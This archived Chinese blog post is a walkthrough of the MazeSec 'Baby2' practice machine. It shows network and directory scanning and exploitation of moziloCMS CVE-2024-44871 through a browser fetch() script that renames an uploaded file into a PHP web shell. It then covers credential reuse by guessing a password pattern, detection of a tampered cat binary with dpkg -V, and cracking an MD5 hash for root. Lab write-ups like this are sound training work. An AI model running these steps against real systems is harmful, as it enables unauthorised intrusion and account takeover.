---
title: Baby2[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Baby2
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 通过信息收集发现moziloCMS的CVE-2024-44871漏洞，利用文件重命名功能获取WebShell，SSH密码重复规律横向移动到tuf用户，使用dpkg -V检测到cat命令被篡改并猜测出root密码完成提权。
license: 版权归原作者所有
content_hash: sha256:848ffcf3298c96b6daf715d0ca11227f9dee8b0139a6b80c1bec6b83611c891c
---

> **原文标题**：Baby2[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Baby2>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.5.229   08:00:27:65:e5:65       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.5.229
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-10-13 18:35 CST
4Nmap scan report for Baby2.lan (192.168.5.229)
5Host is up (0.00052s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    Apache httpd 2.4.62 ((Debian))
14|_http-server-header: Apache/2.4.62 (Debian)
15|_http-title: Site doesn't have a title (text/html).
16MAC Address: 08:00:27:65:E5:65 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
17Device type: general purpose|router
18Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
19OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
20OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
21Network Distance: 1 hop
22Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
23
24TRACEROUTE
25HOP RTT     ADDRESS
261   0.52 ms Baby2.lan (192.168.5.229)
27
28OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
29Nmap done: 1 IP address (1 host up) scanned in 8.19 seconds
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.5.229
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              html,bk,txt,bak,zip,tar,gz,shtml,php,php3
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 278]
19/.php                 (Status: 403) [Size: 278]
20/index.html           (Status: 200) [Size: 144]
21/wordpress            (Status: 301) [Size: 318] [--> http://192.168.5.229/wordpress/]
22/.php                 (Status: 403) [Size: 278]
23/.html                (Status: 403) [Size: 278]
24Progress: 730779 / 2426171 (30.12%)^C
25[!] Keyboard interrupt detected, terminating.
26Progress: 732124 / 2426171 (30.18%)
27===============================================================
28Finished
29===============================================================
```

扫出来的页面是 moziloCMS 3.0，找到这个漏洞 [CVE-2024-44871](https://github.com/sec-fortress/Exploits/tree/main/CVE-2024-44871)，但是利用这个漏洞需要有网站的管理员权限

接着扫 /wordpress

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP/wordpress -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.5.229/wordpress
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              php,php3,txt,html,bk,tar,gz,shtml,bak,zip
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.html                (Status: 403) [Size: 278]
19/.php                 (Status: 403) [Size: 278]
20/index.php            (Status: 200) [Size: 7196]
21/admin                (Status: 301) [Size: 324] [--> http://192.168.5.229/wordpress/admin/]
22/plugins              (Status: 301) [Size: 326] [--> http://192.168.5.229/wordpress/plugins/]
23/install.php          (Status: 200) [Size: 6943]
24/update.php           (Status: 200) [Size: 0]
25/cms                  (Status: 301) [Size: 322] [--> http://192.168.5.229/wordpress/cms/]
26/readme.txt           (Status: 200) [Size: 594]
27/tmp                  (Status: 301) [Size: 322] [--> http://192.168.5.229/wordpress/tmp/]
28/layouts              (Status: 301) [Size: 326] [--> http://192.168.5.229/wordpress/layouts/]
29/gpl.txt              (Status: 200) [Size: 17996]
30Progress: 130478 / 2426171 (5.38%)^C
31[!] Keyboard interrupt detected, terminating.
32Progress: 131337 / 2426171 (5.41%)
33===============================================================
34Finished
35===============================================================
```

扫出来 /wordpress/install.php，先安装，设置好密码然后登录进后台，然后照做就行：<https://github.com/sec-fortress/Exploits/tree/main/CVE-2024-44871>

没找到重命名的入口，在控制台发包

js

```js
1const formData = new URLSearchParams();
2formData.append('action', 'files');
3formData.append('changeart', 'file_rename');
4formData.append('curent_dir', 'Willkommen'); // 文件所在目录
5formData.append('orgfile', 'rev.php.jpg');    // 原始文件名
6formData.append('newfile', 'rev.php');      // 新文件名
7
8fetch('/wordpress/admin/index.php', {
9  method: 'POST',
10  headers: {
11    'Content-Type': 'application/x-www-form-urlencoded',
12  },
13  body: formData.toString()
14})
15.then(response => {
16  if (response.ok) {
17    location.reload();
18  } else {
19    console.error(response.status);
20  }
21})
22.catch(error => {
23  console.error(error);
24});
```

然后访问 <http://192.168.5.229/wordpress/kategorien/Willkommen/dateien/rev.php> 执行命令 `cat /home/aristore/user.txt` 拿到 flag 和 ssh 的账密

cmd

```cmd
1flag{user-b6cc0757c4a3108795d0803f9e82b9d3}
2aristore:aristorearistore
```

# 横向移动

ssh 连上去先

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh aristore@$IP
3The authenticity of host '192.168.5.229 (192.168.5.229)' can't be established.
4ED25519 key fingerprint is SHA256:O2iH79i8PgOwV/Kp8ekTYyGMG8iHT+YlWuYC85SbWSQ.
5This host key is known by the following other names/addresses:
6    ~/.ssh/known_hosts:2: [hashed name]
7    ~/.ssh/known_hosts:4: [hashed name]
8    ~/.ssh/known_hosts:5: [hashed name]
9Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
10Warning: Permanently added '192.168.5.229' (ED25519) to the list of known hosts.
11aristore@192.168.5.229's password:
12Linux Baby2 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
13
14The programs included with the Debian GNU/Linux system are free software;
15the exact distribution terms for each program are described in the
16individual files in /usr/share/doc/*/copyright.
17
18Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
19permitted by applicable law.
20aristore@Baby2:~$
```

在目录下发现 tuf 用户

cmd

```cmd
1aristore@Baby2:~$ ls /home
2aristore  tuf
```

根据前面的密码是用户名重复两遍，因此尝试用 `tuftuf` 密码连接上，结果成功了（后来在 `/home/tuf/...` 文件发现了 `tuf:tuftuf`）

cmd

```cmd
1tuf@Baby2:/home/aristore$ id
2uid=1001(tuf) gid=1001(tuf) groups=1001(tuf)
```

# 提权

这里也可以由前面的规律猜出 root 的密码是用户名重复两遍 `rootroot`（但是忘记试了）

没猜到也没关系，下面是正经的解题过程

第一步可能有点非预期了，直接把 user flag 给读出来了，导致我没发现 cat 被篡改了。事实上拿到反弹 shell 后在`/home/aristore` 下 `cat user.txt` 的话会返回一个 fake flag，然后就该意识到 cat 命令被篡改了

从群主大佬那学到了可以用 `dpkg -V` 排查

> `dpkg -V` （也就是 `dpkg --verify`）的作用是遍历系统上所有由 dpkg 管理的软件包，并将当前安装在系统上的文件与软件包数据库中存储的原始文件信息进行比较。下面是对输出结果的解读方式：
>
> text
>
> ```
> 1??5?????? c /path/to/file
> 2│││││││││ └─ 文件的路径
> 3││││││││└─ 文件的类型
> 4│││││││└─ 校验和 (MD5 checksum)
> 5││││││└─ 设备号 (major/minor device number)
> 6│││││└─ 符号链接 (symlink)
> 7││││└─ 所有组 (group)
> 8│││└─ 所有者 (owner)
> 9││└─ 权限 (permissions)
> 10└┴─ (保留未使用)
> ```
>
> 1. 前面的9个字符 ??5??????
>
> 这9个字符代表9种不同的属性检查。如果某个属性与原始信息**一致**就会显示一个点 `.` ，如果**不一致**就会显示一个代表该属性的**大写字母**，如果是 `?` 则表示无法进行检查（比如文件丢失了）。
>
> - S : 文件大小 (Size)
> - M : 权限和文件类型 (Mode)
> - 5 : **MD5 校验和** (MD5sum)
> - D : 设备号 (Device)
> - L : 符号链接路径 (Link)
> - U : 文件所有者 (User)
> - G : 文件所属组 (Group)
> - T : 修改时间 (mTime)
>
> 2. 中间的单个字符 c
>
> 这个字符代表文件的类型。
>
> - c: 配置文件 (Configuration file)
> - d: 目录 (Directory)
> - f: 普通文件 (File) - *注意：如果没有特殊类型，这里会是空格*
> - l: 符号链接 (Link)
>
> 3. 最后的文件路径
>
> 被报告的文件的完整路径。

回到靶机，用 `dpkg -V` 检查一下：

cmd

```cmd
1aristore@Baby2:/tmp$ dpkg -V
2??5?????? c /etc/irssi.conf
3??5?????? c /etc/apache2/apache2.conf
4??5??????   /bin/cat
5dpkg: warning: systemd: unable to open /var/lib/polkit-1/localauthority/10-vendor.d/systemd-networkd.pkla for hash: Permission denied
6??5??????   /var/lib/polkit-1/localauthority/10-vendor.d/systemd-networkd.pkla
7??5?????? c /etc/grub.d/10_linux
8??5?????? c /etc/grub.d/40_custom
9dpkg: warning: sudo: unable to open /etc/sudoers for hash: Permission denied
10??5?????? c /etc/sudoers
11dpkg: warning: sudo: unable to open /etc/sudoers.d/README for hash: Permission denied
12??5?????? c /etc/sudoers.d/README
13dpkg: warning: inspircd: unable to open /etc/inspircd/inspircd.conf for hash: Permission denied
14??5?????? c /etc/inspircd/inspircd.conf
15dpkg: warning: inspircd: unable to open /etc/inspircd/inspircd.motd for hash: Permission denied
16??5?????? c /etc/inspircd/inspircd.motd
17dpkg: warning: inspircd: unable to open /etc/inspircd/inspircd.rules for hash: Permission denied
18??5?????? c /etc/inspircd/inspircd.rules
19dpkg: warning: packagekit: unable to open /var/lib/polkit-1/localauthority/10-vendor.d/org.freedesktop.packagekit.pkla for hash: Permission denied
20??5??????   /var/lib/polkit-1/localauthority/10-vendor.d/org.freedesktop.packagekit.pkla
21??5?????? c /etc/issue
```

发现 `cat` 命令不对劲

cmd

```cmd
1aristore@Baby2:/tmp$ strings /bin/cat
2#!/bin/bash
3[[ "$1" == user.txt ]] && echo "flag{fake-flag}" && exit 1
4/usr/bin/cat2 "$@"
5# b4b8daf4b8ea9d39568719e1e320076f
```

下面这个 md5 字符串经过[查询](https://www.cmd5.com/default.aspx)得到 `rootroot`，最后登录 root 拿到 flag

cmd

```cmd
1aristore@Baby2:/tmp$ su root
2Password:
3root@Baby2:/tmp# cat /root/root.txt
4flag{root-9741bedefe0f692a60ace05be4311fe5}
```
